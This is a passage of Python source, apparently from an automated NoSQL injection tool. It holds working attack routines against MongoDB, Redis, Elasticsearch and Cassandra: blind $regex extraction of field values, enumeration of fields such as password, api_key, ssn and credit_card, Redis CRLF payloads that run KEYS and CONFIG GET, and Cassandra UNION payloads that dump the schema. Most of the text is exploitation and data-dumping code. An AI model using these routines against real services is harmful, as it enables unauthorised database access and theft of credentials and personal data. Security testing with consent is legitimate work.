        params = parse_qs(parsed.query, keep_blank_values=True)
        extracted = ""

        def _build_params(regex_value: str) -> dict:
            """Build query params injecting $regex on *target* field."""
            p = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
            p[f"{target}[$regex]"] = regex_value
            # Remove bare param if it clashes with operator-injected key
            if target in p and target != f"{target}[$regex]":
                del p[target]
            # When extracting a *different* field, keep the original param
            # satisfied with $ne (always-true condition).
            if field_name and field_name != param:
                p[f"{param}[$ne]"] = ""
                if param in p:
                    del p[param]
            return p

        # Establish true/false baselines first
        try:
            true_params = _build_params(".*")
            true_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                  parsed.params, urlencode(true_params), parsed.fragment))
            async with session.get(true_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                true_body = await resp.text(errors='replace')
                true_len = len(true_body)

            false_params = _build_params("^impossible_val_xyz_99999$")
            false_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                   parsed.params, urlencode(false_params), parsed.fragment))
            async with session.get(false_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                false_body = await resp.text(errors='replace')
                false_len = len(false_body)
        except Exception as e:
            logger.debug(f"[NoSQL] Blind baseline failed: {e}")
            return extracted

        baseline_diff = abs(true_len - false_len)
        if baseline_diff < 50:
            logger.debug(f"[NoSQL] True/false baseline too similar ({baseline_diff}b) — blind not viable")
            return extracted

        for pos in range(max_length):
            found_char = False
            for ch in charset:
                test_regex = f"^{re.escape(extracted + ch)}"
                try:
                    test_params = _build_params(test_regex)
                    test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                          parsed.params, urlencode(test_params), parsed.fragment))

                    async with session.get(test_url, ssl=False,
                                          timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                        body = await resp.text(errors='replace')

                    # Compare against true/false baselines — match = closer to true_len
                    dist_to_true = abs(len(body) - true_len)
                    dist_to_false = abs(len(body) - false_len)
                    if dist_to_true < dist_to_false:
                        extracted += ch
                        found_char = True
                        logger.debug(f"[NoSQL] Extracted: {extracted}")
                        break

                except Exception as e:
                    logger.debug(f"NoSQL/proxy exception: {e}")
                    continue

            if not found_char:
                break

            await asyncio.sleep(0.1)

        return extracted

    # ──────────────────────────────────────────────────────────
    # Redis CRLF command injection
    # ──────────────────────────────────────────────────────────

    REDIS_ERROR_PATTERNS = [
        re.compile(r'WRONGTYPE Operation', re.I),
        re.compile(r'ERR\s+unknown\s+command', re.I),
        re.compile(r'ERR\s+wrong\s+number\s+of\s+arguments', re.I),
        re.compile(r'NOAUTH\s+Authentication', re.I),
        re.compile(r'MOVED\s+\d+\s+', re.I),
        re.compile(r'-ERR\s+', re.I),
        re.compile(r'\+OK\r?\n', re.I),
        re.compile(r'\$\d+\r?\n', re.I),  # Redis bulk string response
        re.compile(r'\*\d+\r?\n', re.I),  # Redis array response
        re.compile(r'redis_version:', re.I),
    ]

    async def _test_redis_injection(
        self, url: str, params: Dict, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Test for Redis CRLF command injection.
        
        Redis uses a line-based protocol (RESP). If user input reaches a
        Redis connection without sanitization, CRLF injection can execute
        arbitrary Redis commands (INFO, CONFIG SET, SLAVEOF, etc.).
        
        Common vector: SSRF-to-Redis or apps that build Redis commands
        from user input (key names, pub/sub channels, Lua scripts).
        """
        results: List[NoSQLResult] = []

        redis_payloads = [
            # CRLF to inject INFO command (returns redis_version if vulnerable)
            ("redis_info", "%0d%0aINFO%0d%0a"),
            ("redis_info_raw", "\r\nINFO\r\n"),
            # CONFIG GET to probe for Redis configuration
            ("redis_config", "%0d%0aCONFIG%20GET%20*%0d%0a"),
            # PING — simplest probe, returns +PONG
            ("redis_ping", "%0d%0aPING%0d%0a"),
            # Null-byte delimited
            ("redis_null", "%00\r\nPING\r\n"),
        ]

        parsed = urlparse(url)
        base_params = parse_qs(parsed.query, keep_blank_values=True)

        for pname in list(params.keys())[:self.max_params]:
            for payload_name, payload in redis_payloads:
                try:
                    test_params = {k: (v[0] if isinstance(v, list) else v)
                                   for k, v in base_params.items()}
                    test_params[pname] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, urlencode(test_params, safe='%'),
                        parsed.fragment,
                    ))

                    async with self._semaphore:
                        async with session.get(
                            test_url, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as resp:
                            body = await resp.text(errors='replace')

                    for pat in self.REDIS_ERROR_PATTERNS:
                        if pat.search(body):
                            results.append(NoSQLResult(
                                url=url,
                                parameter=pname,
                                vulnerable=True,
                                nosql_type="command_injection",
                                dbms="redis",
                                payload_used=f"{pname}={payload_name}",
                                evidence=f"Redis signature: {pat.pattern} matched in response",
                                confidence=0.70,
                                injection_point="url",
                                severity="critical",
                            ))
                            logger.warning(f"[NoSQL][Redis] CRLF injection via '{pname}' @ {url}")
                            return results  # One finding enough

                except Exception as e:
                    logger.debug(f"[NoSQL][Redis] Error: {e}")
                    continue

        return results

    # ──────────────────────────────────────────────────────────
    # Elasticsearch query injection
    # ──────────────────────────────────────────────────────────

    ES_ERROR_PATTERNS = [
        re.compile(r'SearchParseException', re.I),
        re.compile(r'QueryParsingException', re.I),
        re.compile(r'ElasticsearchException', re.I),
        re.compile(r'query_shard_exception', re.I),
        re.compile(r'parsing_exception', re.I),
        re.compile(r'"type"\s*:\s*"search_phase_execution_exception"', re.I),
        re.compile(r'all shards failed', re.I),
        re.compile(r'"error"\s*:\s*\{[^}]*"root_cause"', re.I),
        re.compile(r'org\.elasticsearch', re.I),
        re.compile(r'"_index"\s*:', re.I),  # Indicates ES JSON response
        re.compile(r'"_source"\s*:', re.I),
        re.compile(r'"hits"\s*:\s*\{', re.I),
    ]

    async def _test_elasticsearch_injection(
        self, url: str, params: Dict, session: aiohttp.ClientSession,
        body: str = "", headers: Dict = None,
    ) -> List[NoSQLResult]:
        """Test for Elasticsearch query injection.
        
        If user input is interpolated into ES query DSL (match, bool,
        query_string, script), an attacker can:
        - Escape string context and inject operators (AND/OR/NOT)
        - Use query_string wildcards to dump data (*)
        - Use script fields for RCE (if scripting enabled)
        - Access _search, _msearch, _all endpoints
        """
        results: List[NoSQLResult] = []

        # Check if ES is likely based on response patterns
        is_es = False
        if body:
            for pat in self.ES_ERROR_PATTERNS:
                if pat.search(body):
                    is_es = True
                    break

        es_payloads = [
            # Lucene query syntax escape — wildcard to match everything
            ("es_wildcard", "*"),
            # Boolean query injection
            ("es_boolean", "test\" OR \"1\"=\"1"),
            # query_string injection
            ("es_query_string", "test\" AND _exists_:_id AND \"1\"=\"1"),
            # Script injection (Painless / Groovy)
            ("es_script", '{"script_fields":{"test":{"script":"1+1"}}}'),
            # _all field query
            ("es_all_field", "_all:*"),
            # Range query escape
            ("es_range", "[* TO *]"),
        ]

        parsed = urlparse(url)
        base_params = parse_qs(parsed.query, keep_blank_values=True)

        # Search-like parameters are higher priority
        search_params = {'q', 'query', 'search', 'keyword', 'term', 'filter',
                        'text', 'find', 's', 'search_query', 'keywords'}

        sorted_params = sorted(
            params.keys(),
            key=lambda p: 0 if p.lower() in search_params else 1,
        )

        for pname in sorted_params[:self.max_params]:
            for payload_name, payload in es_payloads:
                try:
                    test_params = {k: (v[0] if isinstance(v, list) else v)
                                   for k, v in base_params.items()}
                    test_params[pname] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, urlencode(test_params),
                        parsed.fragment,
                    ))

                    async with self._semaphore:
                        async with session.get(
                            test_url, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as resp:
                            resp_body = await resp.text(errors='replace')

                    for pat in self.ES_ERROR_PATTERNS:
                        if pat.search(resp_body):
                            # Determine if it's a data-leak or error-based finding
                            is_data = bool(re.search(r'"_source"\s*:', resp_body) or
                                          re.search(r'"hits"\s*:\s*\{', resp_body))
                            results.append(NoSQLResult(
                                url=url,
                                parameter=pname,
                                vulnerable=True,
                                nosql_type="query_injection" if is_data else "error",
                                dbms="elasticsearch",
                                payload_used=f"{pname}={payload_name}",
                                evidence=f"ES signature: {pat.pattern}",
                                data_leaked=resp_body[:500] if is_data else "",
                                confidence=0.75 if is_data else 0.55,
                                injection_point="url",
                                severity="critical" if is_data else "high",
                            ))
                            logger.warning(f"[NoSQL][ES] Query injection via '{pname}' @ {url}")
                            return results

                except Exception as e:
                    logger.debug(f"[NoSQL][ES] Error: {e}")
                    continue

        # Also try POST body with ES query DSL
        es_body_payloads = [
            ("es_match_all", '{"query":{"match_all":{}}}'),
            ("es_bool_inject", '{"query":{"bool":{"must":[{"match_all":{}}]}}}'),
        ]

        for payload_name, payload in es_body_payloads:
            try:
                async with self._semaphore:
                    async with session.post(
                        url, data=payload, ssl=False,
                        headers={"Content-Type": "application/json"},
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        resp_body = await resp.text(errors='replace')

                for pat in self.ES_ERROR_PATTERNS:
                    if pat.search(resp_body):
                        is_data = bool(re.search(r'"_source"\s*:', resp_body) or
                                      re.search(r'"hits"\s*:\s*\{', resp_body))
                        results.append(NoSQLResult(
                            url=url,
                            parameter="(json_body)",
                            vulnerable=True,
                            nosql_type="query_injection" if is_data else "error",
                            dbms="elasticsearch",
                            payload_used=payload_name,
                            evidence=f"ES response to JSON query DSL",
                            data_leaked=resp_body[:500] if is_data else "",
                            confidence=0.80 if is_data else 0.60,
                            injection_point="json_body",
                            severity="critical" if is_data else "high",
                        ))
                        return results

            except Exception as e:
                logger.debug(f"[NoSQL][ES] POST error: {e}")
                continue

        return results

    # ──────────────────────────────────────────────────────────
    # Cassandra CQL injection
    # ──────────────────────────────────────────────────────────

    CQL_ERROR_PATTERNS = [
        re.compile(r'SyntaxException', re.I),
        re.compile(r'InvalidQueryException', re.I),
        re.compile(r'com\.datastax', re.I),
        re.compile(r'org\.apache\.cassandra', re.I),
        re.compile(r'ConfigurationException', re.I),
        re.compile(r'cassandra\.cluster', re.I),
        re.compile(r'NoHostAvailable', re.I),
        re.compile(r'cql.*error', re.I),
        re.compile(r'line \d+:\d+.*mismatched input', re.I),  # CQL parse error
        re.compile(r'no viable alternative at input', re.I),
    ]

    async def _test_cassandra_cql(
        self, url: str, params: Dict, session: aiohttp.ClientSession,
        body: str = "", headers: Dict = None,
    ) -> List[NoSQLResult]:
        """Test for Cassandra CQL injection.
        
        CQL is similar to SQL but lacks subqueries, JOINs, and many
        SQL functions. Injection vectors:
        - String escape: ' OR ''='
        - ALLOW FILTERING bypass
        - Batch statement injection
        - Token() function abuse for partition key enumeration
        """
        results: List[NoSQLResult] = []

        cql_payloads = [
            # Single-quote string escape
            ("cql_quote", "test' OR ''='"),
            # Double single-quote (CQL escape)
            ("cql_escape", "test'' OR 1=1--"),
            # ALLOW FILTERING injection
            ("cql_filter", "test' ALLOW FILTERING--"),
            # Batch injection
            ("cql_batch", "test'; BEGIN BATCH INSERT INTO test (id) VALUES ('x') APPLY BATCH;--"),
            # token() function for partition key enum
            ("cql_token", "test' AND token(id) > token('') ALLOW FILTERING--"),
            # Type casting probe (Cassandra-specific error messages)
            ("cql_typecast", "test' AND id = (int)'0'--"),
        ]

        parsed = urlparse(url)
        base_params = parse_qs(parsed.query, keep_blank_values=True)

        for pname in list(params.keys())[:self.max_params]:
            for payload_name, payload in cql_payloads:
                try:
                    test_params = {k: (v[0] if isinstance(v, list) else v)
                                   for k, v in base_params.items()}
                    test_params[pname] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, urlencode(test_params),
                        parsed.fragment,
                    ))

                    async with self._semaphore:
                        async with session.get(
                            test_url, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as resp:
                            resp_body = await resp.text(errors='replace')

                    for pat in self.CQL_ERROR_PATTERNS:
                        if pat.search(resp_body):
                            results.append(NoSQLResult(
                                url=url,
                                parameter=pname,
                                vulnerable=True,
                                nosql_type="cql_injection",
                                dbms="cassandra",
                                payload_used=f"{pname}={payload_name}",
                                evidence=f"CQL signature: {pat.pattern}",
                                confidence=0.65,
                                injection_point="url",
                                severity="high",
                            ))
                            logger.warning(f"[NoSQL][CQL] Injection via '{pname}' @ {url}")
                            return results

                except Exception as e:
                    logger.debug(f"[NoSQL][CQL] Error: {e}")
                    continue

        return results

    # ══════════════════════════════════════════════════════════════
    #  v2.0: SCHEMA ENUMERATION VIA BLIND $regex
    # ══════════════════════════════════════════════════════════════
    #  After confirming a blind NoSQL injection, we brute-force
    #  field names character-by-character using $regex on each
    #  candidate field, then extract values with extract_field_blind.

    COMMON_FIELD_NAMES = [
        "username", "password", "email", "name", "role", "token",
        "secret", "api_key", "apikey", "admin", "flag", "hash",
        "salt", "session", "credit_card", "ssn", "phone", "address",
        "first_name", "last_name", "user", "pass", "passwd", "pwd",
        "key", "access_token", "refresh_token", "auth", "otp",
    ]

    async def enumerate_schema_blind(
        self, url: str, param: str, session: aiohttp.ClientSession,
        max_fields: int = 20,
    ) -> Dict[str, List[str]]:
        """Enumerate MongoDB field names via blind $regex probing.

        For each candidate field name, injects ``field[$regex]=.*`` and
        checks whether the response looks like a true-condition. Discovered
        fields are then extracted with ``extract_field_blind``.

        Returns:
            ``{"field_name": ["extracted_value", ...], ...}``
        """
        discovered: Dict[str, List[str]] = {}
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if param not in params:
            return discovered

        # True-condition baseline: param[$regex]=.*
        try:
            true_params = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
            true_params[f"{param}[$ne]"] = ""
            if param in true_params:
                del true_params[param]
            true_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                  parsed.params, urlencode(true_params), parsed.fragment))
            async with session.get(true_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                true_body = await resp.text(errors='replace')
                true_len = len(true_body)
        except Exception:
            return discovered

        # False-condition baseline
        try:
            false_params = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
            false_params[f"{param}[$regex]"] = "^impossible_val_xyz_99999$"
            if param in false_params:
                del false_params[param]
            false_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                   parsed.params, urlencode(false_params), parsed.fragment))
            async with session.get(false_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                false_body = await resp.text(errors='replace')
                false_len = len(false_body)
        except Exception:
            return discovered

        if abs(true_len - false_len) < 50:
            return discovered  # Blind not viable

        logger.info(f"[NoSQL] Schema enum started on {url} via param '{param}'")

        for field_name in self.COMMON_FIELD_NAMES[:max_fields]:
            try:
                test_params = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
                # Inject $regex on the candidate field
                test_params[f"{field_name}[$regex]"] = ".*"
                # Keep the confirmed-vulnerable param satisfied
                test_params[f"{param}[$ne]"] = ""
                for rm in (param, field_name):
                    if rm in test_params and rm not in (f"{param}[$ne]", f"{field_name}[$regex]"):
                        del test_params[rm]

                test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                      parsed.params, urlencode(test_params), parsed.fragment))

                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    body = await resp.text(errors='replace')

                dist_true = abs(len(body) - true_len)
                dist_false = abs(len(body) - false_len)
                if dist_true < dist_false:
                    # Field exists! Extract its value.
                    value = await self.extract_field_blind(
                        url, param, session,
                        charset="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@._-",
                        max_length=48,
                        field_name=field_name,
                    )
                    discovered[field_name] = [value] if value else ["(exists, extraction failed)"]
                    logger.info(f"[NoSQL] Schema enum: field '{field_name}' = '{value[:30]}...'")
            except Exception as e:
                logger.debug(f"[NoSQL] Schema enum error for '{field_name}': {e}")

            await asyncio.sleep(0.05)

        return discovered

    # ══════════════════════════════════════════════════════════════
    #  v2.0: MULTI-DB DUMP (ES _search, Redis KEYS/CONFIG, Cassandra)
    # ══════════════════════════════════════════════════════════════

    async def multi_db_dump(
        self, url: str, session: aiohttp.ClientSession,
        confirmed_db: str = "",
    ) -> List[NoSQLResult]:
        """Auto-dump data from confirmed NoSQL targets.

        Dispatches to DB-specific dump routines based on ``confirmed_db``.
        Falls back to trying all three if no specific DB is confirmed.

        Returns additional NoSQLResult entries with ``data_leaked`` populated.
        """
        results: List[NoSQLResult] = []

        db = confirmed_db.lower() if confirmed_db else ""

        if db in ("", "elasticsearch"):
            results.extend(await self._dump_elasticsearch(url, session))
        if db in ("", "redis"):
            results.extend(await self._dump_redis(url, session))
        if db in ("", "cassandra"):
            results.extend(await self._dump_cassandra_schema(url, session))

        return results

    # ── Elasticsearch _search dump ──────────────────────────────

    async def _dump_elasticsearch(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Attempt to dump data via Elasticsearch _search API.

        Tries common ES endpoints: /_search, /_all/_search, /INDEX/_search.
        If hits are returned, data is captured into ``data_leaked``.
        """
        results: List[NoSQLResult] = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        es_dump_endpoints = [
            f"{base}/_search?size=50&pretty",
            f"{base}/_all/_search?size=50&pretty",
            f"{base}/_cat/indices?v",
            f"{base}/_mapping?pretty",
        ]

        # Try to discover index names from /_cat/indices first
        discovered_indices: List[str] = []
        try:
            async with session.get(f"{base}/_cat/indices?format=json", ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                if resp.status == 200:
                    body = await resp.text(errors='replace')
                    try:
                        indices = json.loads(body)
                        discovered_indices = [
                            idx.get("index", "") for idx in indices
                            if not idx.get("index", "").startswith(".")
                        ][:10]
                    except Exception:
                        pass
        except Exception:
            pass

        for idx in discovered_indices:
            es_dump_endpoints.append(f"{base}/{idx}/_search?size=50&pretty")

        for endpoint in es_dump_endpoints:
            try:
                async with self._semaphore:
                    async with session.get(endpoint, ssl=False,
                                          timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status

                if status != 200:
                    continue

                # Check for actual ES data
                is_data = bool(re.search(r'"_source"\s*:', body) or
                              re.search(r'"hits"\s*:\s*\{', body))
                is_index_list = '"index"' in body and '"docs.count"' in body

                if is_data or is_index_list:
                    leak_type = "index_listing" if is_index_list else "document_dump"
                    results.append(NoSQLResult(
                        url=endpoint,
                        parameter="(_search)",
                        vulnerable=True,
                        nosql_type=f"data_dump_{leak_type}",
                        dbms="elasticsearch",
                        payload_used=endpoint,
                        evidence=f"ES {leak_type}: {len(body)} bytes",
                        data_leaked=body[:2000],
                        confidence=0.90,
                        injection_point="url",
                        severity="critical",
                    ))
                    logger.warning(f"[NoSQL][ES] Data dump via {endpoint}")
            except Exception as e:
                logger.debug(f"[NoSQL][ES] Dump error for {endpoint}: {e}")

        # POST _search with match_all
        try:
            async with self._semaphore:
                async with session.post(
                    f"{base}/_search", json={"query": {"match_all": {}}, "size": 50},
                    ssl=False, headers={"Content-Type": "application/json"},
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors='replace')
                    if resp.status == 200 and '"_source"' in body:
                        results.append(NoSQLResult(
                            url=f"{base}/_search",
                            parameter="(match_all)",
                            vulnerable=True,
                            nosql_type="data_dump_match_all",
                            dbms="elasticsearch",
                            payload_used='{"query":{"match_all":{}},"size":50}',
                            evidence=f"ES match_all returned data: {len(body)} bytes",
                            data_leaked=body[:2000],
                            confidence=0.95,
                            injection_point="json_body",
                            severity="critical",
                        ))
        except Exception as e:
            logger.debug(f"[NoSQL][ES] match_all dump error: {e}")

        return results

    # ── Redis KEYS / CONFIG GET dump ────────────────────────────

    async def _dump_redis(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Attempt to dump Redis keys/config via CRLF command injection.

        Injects KEYS *, CONFIG GET *, and INFO commands through the already-
        confirmed injection point. Data is captured into ``data_leaked``.
        """
        results: List[NoSQLResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        redis_dump_commands = [
            ("KEYS_star", "%0d%0aKEYS *%0d%0a", r'(\*\d+\r?\n|^\$\d+\r?\n)'),
            ("CONFIG_GET", "%0d%0aCONFIG GET *%0d%0a", r'(requirepass|dir|dbfilename|bind)'),
            ("INFO_server", "%0d%0aINFO server%0d%0a", r'(redis_version:|uptime_in_seconds:)'),
            ("INFO_keyspace", "%0d%0aINFO keyspace%0d%0a", r'(db\d+:keys=)'),
            ("DBSIZE", "%0d%0aDBSIZE%0d%0a", r':\d+'),
        ]

        for pname in list(params.keys())[:self.max_params]:
            for cmd_name, payload, pattern in redis_dump_commands:
                try:
                    test_params = {k: (v[0] if isinstance(v, list) else v)
                                   for k, v in params.items()}
                    test_params[pname] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, urlencode(test_params, safe='%'),
                        parsed.fragment,
                    ))

                    async with self._semaphore:
                        async with session.get(test_url, ssl=False,
                                              timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                            body = await resp.text(errors='replace')

                    if re.search(pattern, body):
                        results.append(NoSQLResult(
                            url=url,
                            parameter=pname,
                            vulnerable=True,
                            nosql_type=f"data_dump_{cmd_name}",
                            dbms="redis",
                            payload_used=f"{pname}={cmd_name}",
                            evidence=f"Redis {cmd_name} returned data",
                            data_leaked=body[:2000],
                            confidence=0.85,
                            injection_point="url",
                            severity="critical",
                        ))
                        logger.warning(f"[NoSQL][Redis] Data dump via {cmd_name} on '{pname}'")

                except Exception as e:
                    logger.debug(f"[NoSQL][Redis] Dump error: {e}")

        return results

    # ── Cassandra system_schema dump ────────────────────────────

    async def _dump_cassandra_schema(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Attempt to dump Cassandra schema via CQL injection.

        Injects ``UNION SELECT ... FROM system_schema.tables`` and
        ``system_schema.columns`` to enumerate keyspaces, tables, columns.
        """
        results: List[NoSQLResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        cql_dump_payloads = [
            ("system_schema_tables",
             "' UNION ALL SELECT keyspace_name,table_name FROM system_schema.tables--",
             r'(system|system_auth|system_schema)'),
            ("system_schema_columns",
             "' UNION ALL SELECT keyspace_name,column_name FROM system_schema.columns--",
             r'(keyspace_name|column_name|partition_key)'),
            ("system_schema_keyspaces",
             "' UNION ALL SELECT keyspace_name,durable_writes FROM system_schema.keyspaces--",
             r'(true|false|SimpleStrategy)'),
        ]

        for pname in list(params.keys())[:self.max_params]:
            for dump_name, payload, pattern in cql_dump_payloads:
                try:
                    test_params = {k: (v[0] if isinstance(v, list) else v)
                                   for k, v in params.items()}
                    test_params[pname] = payload
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, urlencode(test_params),
                        parsed.fragment,
                    ))

                    async with self._semaphore:
                        async with session.get(test_url, ssl=False,
                                              timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                            body = await resp.text(errors='replace')

                    if re.search(pattern, body, re.I):
                        results.append(NoSQLResult(
                            url=url,
                            parameter=pname,
                            vulnerable=True,
                            nosql_type=f"schema_dump_{dump_name}",
                            dbms="cassandra",
                            payload_used=f"{pname}={dump_name}",
                            evidence=f"Cassandra {dump_name} returned schema data",
                            data_leaked=body[:2000],
                            confidence=0.80,
                            injection_point="url",
                            severity="critical",
                        ))
                        logger.warning(f"[NoSQL][CQL] Schema dump via {dump_name}")
                except Exception as e:
                    logger.debug(f"[NoSQL][CQL] Dump error: {e}")

        return results

    # ══════════════════════════════════════════════════════════════
    #  v2.0: SEVERITY CLASSIFICATION
    # ══════════════════════════════════════════════════════════════

    @staticmethod
    def classify_severity(result: 'NoSQLResult') -> str:
        """Classify severity for a NoSQLResult based on type, DB, data leaked.

        Returns one of: critical, high, medium, low.
        Mutates ``result.severity`` in-place and returns it.
        """
        sev = "medium"

        # Critical: RCE, auth bypass, data dump, JS injection, schema dump
        if result.nosql_type in (
            "auth_bypass", "js_injection", "time_blind", "command_injection",
        ):
            sev = "critical"
        elif result.nosql_type.startswith("data_dump") or result.nosql_type.startswith("schema_dump"):
            sev = "critical"
        elif result.nosql_type == "query_injection" and result.data_leaked:
            sev = "critical"
        # High: confirmed operator injection, boolean blind
        elif result.nosql_type in ("operator", "boolean_blind", "cql_injection"):
            sev = "high"
        # Medium: error-based only
        elif result.nosql_type == "error":
            sev = "medium"
        # Data leaked always bumps to critical
        if result.data_leaked:
            sev = "critical"

        result.severity = sev
        return sev
